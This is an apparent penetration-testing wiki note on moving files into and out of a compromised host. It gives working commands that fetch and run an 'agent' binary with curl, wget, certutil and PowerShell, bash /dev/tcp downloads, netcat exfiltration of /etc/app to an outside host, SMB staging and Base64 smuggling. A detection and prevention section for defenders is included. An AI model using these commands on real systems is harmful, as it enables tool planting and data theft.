---
title: "File Transfers"
created: 2026-12-25
updated: 2026-12-25
type: technique
tags: [technique, shells, post-exploitation, linux, windows]
---

# File Transfers

A shell on a target is only half the work. Sooner or later a tool has to go in, or a file has to come out. Which way works depends on three questions:

1. **Which direction can connect?** Usually only the target can reach you, the same situation as with a reverse shell.
2. **What is installed there?** `curl` is missing on many containers and small servers.
3. **What does the network let out?** Often only 80 and 443.

How to run the web server on your side and how to read its log is in [[HTTP Server]]. This note helps you choose the way, covers what to do when HTTP doesn't work, and shows what a defender sees.

Everything for Linux ran in a lab with a file of 300,000 random bytes, compared by checksum on both sides. The PowerShell lines ran in PowerShell 7.4 on Linux. The SMB server was tested with a Linux client. The lines with `certutil`, `net use` and `copy` follow the Microsoft documentation.

---

## Choose the Way

![First question: can the target reach you over HTTP? Then download. If not, over another port? Then netcat or SMB. If not, send the file as text through the shell itself.](../Attachments/figures/transfer-choose.svg)

| Situation | Into the target | Out of the target |
|-----------|-----------------|-------------------|
| HTTP out is allowed | `curl`, `wget`, `Invoke-WebRequest` | Upload to an [[HTTP Server#Receive a File\|upload server]] |
| Any other port out | Netcat, `/dev/tcp`, SMB | The same |
| You have SSH access | `scp`, `rsync` or a pipe through `ssh` | The same |
| No connection at all, only the shell | Base64 through the shell | Base64 through the shell |

**Always compare the checksum.** A cut-off file or an error page saved under the tool's name causes strange errors much later:

```bash
sha256sum tool.bin                       # Linux
```

```powershell
Get-FileHash tool.bin                    # PowerShell, SHA-256 by default
certutil -hashfile tool.bin SHA256       # cmd
```

---

## Download over HTTP

```bash
# On your side
sudo python3 -m http.server 80 -d /srv/www
```

**Linux:**

```bash
wget http://192.0.2.10/agent -O /tmp/agent && chmod +x /tmp/agent
curl -o /tmp/agent http://192.0.2.10/agent
```

**Windows:**

```powershell
Invoke-WebRequest -UseBasicParsing http://192.0.2.10/agent.exe -OutFile $env:TEMP\agent.exe
(New-Object Net.WebClient).DownloadFile('http://192.0.2.10/agent.exe', "$env:TEMP\agent.exe")
```

```cmd
curl.exe -o %TEMP%\agent.exe http://192.0.2.10/agent.exe
certutil -urlcache -split -f http://192.0.2.10/agent.exe %TEMP%\agent.exe
```

- **`curl.exe` comes with Windows 10 and 11.** In Windows PowerShell 5.1, plain `curl` is a different thing: an alias for `Invoke-WebRequest` with other options. Write `curl.exe`.
- **`-UseBasicParsing` avoids a question.** Since the updates of December 2025, Windows PowerShell 5.1 can ask for confirmation without it. In a simple shell you never see the question, and everything hangs.
- **Old PowerShell and HTTPS.** `Could not create SSL/TLS secure channel` means it offers only old TLS versions. This helps for the session: `[Net.ServicePointManager]::SecurityProtocol = 'Tls12'`.
- **`certutil` is a tool for certificates.** Its download function is a side effect. Defenders know it, and antivirus products report it.

### Without curl and wget

Bash can open a TCP connection by itself, so it can speak simple HTTP too:

```bash
exec 3<>/dev/tcp/192.0.2.10/80
printf 'GET /agent HTTP/1.0\r\n\r\n' >&3
sed '1,/^\r$/d' <&3 > /tmp/agent          # cuts off the HTTP header
```

Python, Perl, PHP and Ruby can all download as well, if one of them is there:

```bash
python3 -c 'import urllib.request as u; u.urlretrieve("http://192.0.2.10/agent", "/tmp/agent")'
```

---

## Through a Raw Port

No protocol, just bytes. The side that **listens** should be yours, for the same reason as with a reverse shell. The direction of the file is independent of that:

```bash
# File INTO the target
sudo nc -lvnN 443 < agent                              # you: listen and send
cat < /dev/tcp/192.0.2.10/443 > /tmp/agent        # target (bash)

# File OUT of the target
sudo nc -lvn 443 > loot.tar.gz                         # you: listen and receive
tar czf - /etc/app | cat > /dev/tcp/192.0.2.10/443      # target (bash)
```

- Ports below 1024 need root on your side on most systems, hence `sudo`.
- `-N` ends the connection after the last byte. Without it, both sides wait for each other, and it looks as if the transfer hangs. That option belongs to the OpenBSD version of netcat. The traditional one uses `-q 0`.
- Nothing here is encrypted. For client data use the TLS form of [[Shells and Listeners|socat]] or SSH.

---

## With SSH

If you have any SSH access, use it. It is encrypted and needs nothing extra:

```bash
scp agent mira@192.0.2.45:/tmp/
scp mira@192.0.2.45:/var/backups/app.tar.gz .

# No scp or sftp on the other side? A pipe always works
ssh mira@192.0.2.45 'cat > /tmp/agent' < agent
tar czf - tools/ | ssh mira@192.0.2.45 'tar xzf - -C /tmp'
```

For machines behind the first one, `scp -J` jumps through it, see [[SSH Tunnels]].

---

## With SMB, for Windows

Windows can copy from a network share like from a folder. No download command is needed, and a program can even start directly from the share:

```bash
# On your side, with Impacket
sudo smbserver.py drop ./share -smb2support -username lab -password 'Harbor-Slate-29'
```

```cmd
net use \\192.0.2.10\drop /user:lab Harbor-Slate-29
copy \\192.0.2.10\drop\agent.exe %TEMP%\
copy C:\backup\app.zip \\192.0.2.10\drop\
net use \\192.0.2.10\drop /delete
```

- **Set a user name and password.** Current Windows versions refuse shares without a login.
- **It needs port 445 out.** Many networks block it towards the internet, and they should, see [[NTLM Relay and Coercion]].
- **Log in as your own lab account only.** Without `/user:`, Windows offers the login of the current user to your server first. Its NetNTLM hash then lies in your log, which is sensitive data you have to protect and report.

---

## As Text, Through the Shell Itself

When nothing can connect, the shell you already have is a channel. It carries text, so turn the file into text first:

![The file becomes Base64 text, the text is pasted into the shell, the target turns it back into a file, and the checksum shows whether it arrived complete](../Attachments/figures/transfer-base64.svg)

```bash
# On your side
gzip -c agent | base64 > agent.b64

# On the target: paste the text between the two lines
cat > /tmp/a.b64 << 'EOT'
H4sICPw5LmsAA3Rvb2wuYmluAAA...
EOT
base64 -d /tmp/a.b64 | gunzip > /tmp/agent
sha256sum /tmp/agent
```

```powershell
[IO.File]::WriteAllBytes("$env:TEMP\agent.exe", [Convert]::FromBase64String((Get-Content a.b64 -Raw)))
```

```cmd
certutil -decode a.b64 agent.exe
```

For Windows, leave out `gzip` on your side: `base64 agent.exe > a.b64`.

To get a file **out**, run `base64 file` on the target and copy the text from your terminal.

Base64 makes a file a third larger: 300,000 bytes became 400,000 characters. Long lines have limits, and some of them fail silently:

| Where | Limit | Message |
|-------|-------|---------|
| Linux terminal, one pasted line | 4,095 characters | **None.** The rest is simply missing |
| Linux, one argument | 131,072 bytes | `Argument list too long` |
| Windows `cmd.exe` | 8,191 characters | The line is cut or refused |

So keep the line breaks that `base64` makes by itself (76 characters each), and don't use `-w0` for text that you paste. Large files are easier in parts: `split -l 500 agent.b64 part.`

---

## When It Doesn't Work

| What you see | Usual reason |
|--------------|--------------|
| No line in your web server's log | The target can't reach you: wrong address, blocked port, no route. Try 443 or 80 |
| `404` in the log | Wrong name or wrong directory. The way itself works |
| `cannot execute binary file` | Wrong architecture. Compare `uname -m` with `file agent` |
| `Permission denied` when you start it | No `x`, or `/tmp` is mounted `noexec`. Check with `findmnt -T /tmp` |
| `not found`, although the file is there | A library or the loader is missing. Use a statically linked program |
| The file is a few hundred bytes of HTML | An error page. Look with `head` |
| A text file arrives with a different checksum | Line endings changed, or FTP sent it in text mode |
| It arrives on Windows and is gone a second later | The antivirus removed it. That is a result for the report |

---

## Detection and Prevention

Bringing tools in is ATT&CK **T1105**, taking data out over another protocol than the main channel is **T1048**.

| Trace | Where |
|-------|-------|
| `curl`, `wget`, `certutil` or PowerShell as a child of a web server or an Office program | Process events: 4688 with command line, Sysmon 1, [[Auditing\|auditd]] |
| `certutil` with `-urlcache` or `-decode` | The same. Rare in normal use, so a good alarm |
| A download from a bare IP address or a high port | Proxy, firewall, DNS (no lookup before the connection) |
| A new program in `/tmp`, `/dev/shm`, `%TEMP%` or `C:\Windows\Temp` | File events, Sysmon 11 |
| SMB from a client to the internet | Firewall. Should never happen |
| Much more data going out than coming in | Flow data from the firewall |

**What helps most:** servers may only connect to the addresses they need. That stops nearly every row of the first table on this page. After that come an allow list for programs, `noexec` on temporary directories (it slows down but doesn't stop, because an interpreter can still run a script from there), and blocking 445 to the outside.

**In an engagement:** write down every file you place, with path, time and checksum, and remove it at the end. Take only as much data as you need for the proof.

---

## Related Notes

- [[HTTP Server]] — serving and receiving files with Python
- [[Shells and Listeners]] — getting the shell in the first place
- [[SSH Tunnels]] — reaching machines behind the first one
- [[Pivoting Basics]] — when the target can't reach you directly
- [[FTP]] and [[SMB]] — the services themselves
- [[Windows Event IDs & Attack Patterns]] — the events named above

---

## References

- [Bash manual: Redirections, /dev/tcp](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)
- [Microsoft Learn: Invoke-WebRequest](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest)
- [Microsoft Support: Invoke-WebRequest asks for confirmation](https://support.microsoft.com/help/5074596)
- [Microsoft Learn: certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [Microsoft Learn: Command prompt line string limitation](https://learn.microsoft.com/en-us/troubleshoot/windows-client/shell-experience/command-line-string-limitation)
- [Microsoft Learn: Guest access in SMB2 and SMB3 is disabled](https://learn.microsoft.com/en-US/troubleshoot/windows-server/networking/guest-access-in-smb2-is-disabled-by-default)
- [Impacket: smbserver.py](https://github.com/fortra/impacket/blob/master/examples/smbserver.py)
- [MITRE ATT&CK: T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [MITRE ATT&CK: T1048 Exfiltration Over Alternative Protocol](https://attack.mitre.org/techniques/T1048/)
